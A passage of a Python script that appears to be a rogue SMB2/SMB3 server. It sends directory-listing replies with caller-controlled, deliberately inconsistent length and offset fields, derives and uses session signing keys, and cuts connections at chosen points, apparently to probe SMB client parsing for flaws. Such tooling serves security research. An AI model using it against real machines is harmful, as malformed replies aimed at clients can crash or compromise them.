                                    hdr["session_id"],
                                    hdr["tree_id"],
                                    "",
                                    declared_len=0,
                                    data_override=b"",
                                )
                            )
                            print(
                                "[*] conn[{}] tx query_directory appledouble_empty".format(conn_idx),
                                flush=True,
                            )
                        elif should_emit_dir:
                            query_dir_match_count += 1
                            response_name = qd["pattern"] if args.query_dir_name == "__pattern__" else args.query_dir_name
                            response_size = 0
                            response_attrs = 0x10
                            response_file_id = 1
                            if args.increment_file_ids and response_name not in ("", ".", "..", "*"):
                                response_size = nonroot_file_size
                                response_attrs = nonroot_file_attrs
                                response_file_id = next_file_id
                                next_file_id += 1
                            responses.append(
                                query_directory_response(
                                    hdr["message_id"],
                                    hdr["session_id"],
                                    hdr["tree_id"],
                                    response_name,
                                    entry_count=query_dir_entry_count,
                                    second_name=args.query_dir_second_name,
                                    struct_size=qd_struct_size,
                                    declared_len=qd_declared_len,
                                    data_override=qd_data_override,
                                    next_entry_offset=query_dir_next_offset,
                                    second_next_entry_offset=query_dir_second_next_offset,
                                    file_name_len=query_dir_file_name_len,
                                    second_file_name_len=query_dir_second_file_name_len,
                                    actual_len=query_dir_actual_len,
                                    second_actual_len=query_dir_second_actual_len,
                                    pad_to_next=args.query_dir_pad_to_next,
                                    align_first_to_next=not args.query_dir_no_align_first_next,
                                    file_size=response_size,
                                    file_attrs=response_attrs,
                                    file_id=response_file_id,
                                )
                            )
                            print(
                                f"[*] conn[{conn_idx}] tx query_directory entries "
                                f"struct_size={qd_struct_size} declared_len="
                                f"{qd_declared_len if qd_declared_len is not None else 'actual'} "
                                f"match_count={query_dir_match_count} "
                                f"name={response_name!r} second_name={args.query_dir_second_name!r} "
                                f"size={response_size} attrs={response_attrs:#x} "
                                f"file_id={response_file_id:#x} "
                                f"entries={query_dir_entry_count} "
                                f"next={query_dir_next_offset:#x} actual_len="
                                f"{query_dir_actual_len or 'entry'} second_next="
                                f"{query_dir_second_next_offset:#x} second_actual_len="
                                f"{query_dir_second_actual_len or 'entry'} "
                                f"file_name_len={query_dir_file_name_len if query_dir_file_name_len is not None else 'actual'} "
                                f"second_file_name_len={query_dir_second_file_name_len if query_dir_second_file_name_len is not None else 'actual'} "
                                f"pad_to_next={args.query_dir_pad_to_next} "
                                f"align_first_to_next={not args.query_dir_no_align_first_next}",
                                flush=True,
                            )
                        else:
                            responses.append(
                                error_response(
                                    SMB2_QUERY_DIRECTORY,
                                    hdr["message_id"],
                                    query_dir_miss_status,
                                    hdr["session_id"],
                                    hdr["tree_id"],
                                )
                            )
                            print(
                                f"[*] conn[{conn_idx}] tx query_directory miss_status={query_dir_miss_status:#x}",
                                flush=True,
                            )
                            if args.query_dir_miss_stops_compound:
                                print(
                                    f"[*] conn[{conn_idx}] query_directory miss stopping compound replies",
                                    flush=True,
                                )
                                break
                    elif hdr["command"] == SMB2_CHANGE_NOTIFY:
                        responses.append(change_notify_response(hdr["message_id"], hdr["session_id"], hdr["tree_id"]))
                        print(f"[*] conn[{conn_idx}] tx change_notify empty", flush=True)
                    else:
                        responses.append(error_response(hdr["command"], hdr["message_id"], STATUS_NOT_SUPPORTED, hdr["session_id"], hdr["tree_id"]))
                        print(f"[*] conn[{conn_idx}] tx unsupported command={hdr['command']} status=STATUS_NOT_SUPPORTED", flush=True)
                    if (
                        args.close_after_command >= 0
                        and hdr["command"] == args.close_after_command
                        and conn_idx >= args.close_after_conn_min
                        and (
                            args.close_after_conn_max < 0
                            or conn_idx <= args.close_after_conn_max
                        )
                        and command_counts[hdr["command"]] >= args.close_after_command_count
                    ):
                        stop_after_response = True
                        print(
                            f"[*] conn[{conn_idx}] close-after command={hdr['command']} "
                            f"count={command_counts[hdr['command']]}",
                            flush=True,
                        )

                if responses:
                    try:
                        if delay_before_send > 0:
                            print(
                                f"[*] conn[{conn_idx}] delaying response {delay_before_send:.3f}s",
                                flush=True,
                            )
                            time.sleep(delay_before_send)
                        out_payload = chain_smb2_responses(responses)
                        first = parse_smb2_header(out_payload)
                        if (
                            dialect == 0x0311
                            and first
                            and first["command"] in (SMB2_NEGOTIATE, SMB2_SESSION_SETUP)
                        ):
                            preauth_hash = smb311_preauth_update(preauth_hash, out_payload)
                            print(
                                f"[*] conn[{conn_idx}] smb311 preauth tx command={first['command']} hash={preauth_hash.hex()}",
                                flush=True,
                            )
                            if pending_smb311_session_keys and first["command"] == SMB2_SESSION_SETUP:
                                signing_key_candidates = smb311_signing_key_candidates(
                                    pending_smb311_session_keys,
                                    preauth_hash,
                                )
                                for key_name, candidate, candidate_alg in signing_key_candidates:
                                    print(
                                        f"[*] SMB311 signing key {key_name}:{candidate_alg}={candidate.hex()}",
                                        flush=True,
                                    )
                                selected = select_signing_key(signing_key_candidates, args.signing_key_filter)
                                if selected:
                                    signing_key_name, signing_key, signing_alg = selected
                                    print(
                                        f"[*] conn[{conn_idx}] SMB311 selected signing key {signing_key_name}:{signing_alg}",
                                        flush=True,
                                    )
                                    if conn_idx == 0:
                                        with primary_signing_lock:
                                            primary_signing["name"] = signing_key_name
                                            primary_signing["key"] = signing_key
                                            primary_signing["alg"] = signing_alg
                                            primary_signing["candidates"] = list(signing_key_candidates)
                                elif args.signing_key_filter:
                                    print(
                                        f"[*] conn[{conn_idx}] SMB311 no signing key matched filter={args.signing_key_filter!r}",
                                        flush=True,
                                    )
                                pending_smb311_session_keys = None
                        sign_session_setup = (
                            first
                            and first["command"] == SMB2_SESSION_SETUP
                            and args.sign_session_setup_conn_min >= 0
                            and conn_idx >= args.sign_session_setup_conn_min
                        )
                        if (
                            dialect >= 0x0300
                            and not args.no_sign_responses
                            and first
                            and (first["command"] != SMB2_SESSION_SETUP or sign_session_setup)
                        ):
                            response_key = signing_key
                            response_alg = signing_alg
                            response_key_name = signing_key_name
                            if sign_session_setup and args.sign_session_setup_use_primary:
                                with primary_signing_lock:
                                    if primary_signing["key"]:
                                        response_key = primary_signing["key"]
                                        response_alg = primary_signing["alg"]
                                        response_key_name = primary_signing["name"]
                            if response_key:
                                out_payload = sign_smb3_response(out_payload, response_key, response_alg)
                                print(
                                    f"[*] conn[{conn_idx}] signed response command={first['command']} key={response_key_name}:{response_alg}",
                                    flush=True,
                                )
                        send_nbt(conn, out_payload, post_nbt_trailer)
                    except OSError as e:
                        print(f"[*] conn[{conn_idx}] send stop: {e}", flush=True)
                        break
                if stop_after_response:
                    break
        finally:
            conn.close()
            print(f"[*] conn[{conn_idx}] closed", flush=True)

    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((args.listen, args.port))
    s.listen(args.max_conns)
    s.settimeout(0.5)
    print(f"[*] listening {args.listen}:{args.port}", flush=True)

    threads = []
    deadline = time.monotonic() + args.timeout
    while time.monotonic() < deadline and len(threads) < args.max_conns:
        try:
            conn, addr = s.accept()
        except socket.timeout:
            if threads and not args.keep_listening_after_idle and not any(t.is_alive() for t in threads):
                break
            continue
        t = threading.Thread(target=serve_connection, args=(conn, addr, len(threads)))
        t.start()
        threads.append(t)

    for t in threads:
        remaining = max(0.1, deadline - time.monotonic())
        t.join(remaining)
    s.close()


if __name__ == "__main__":
    main()
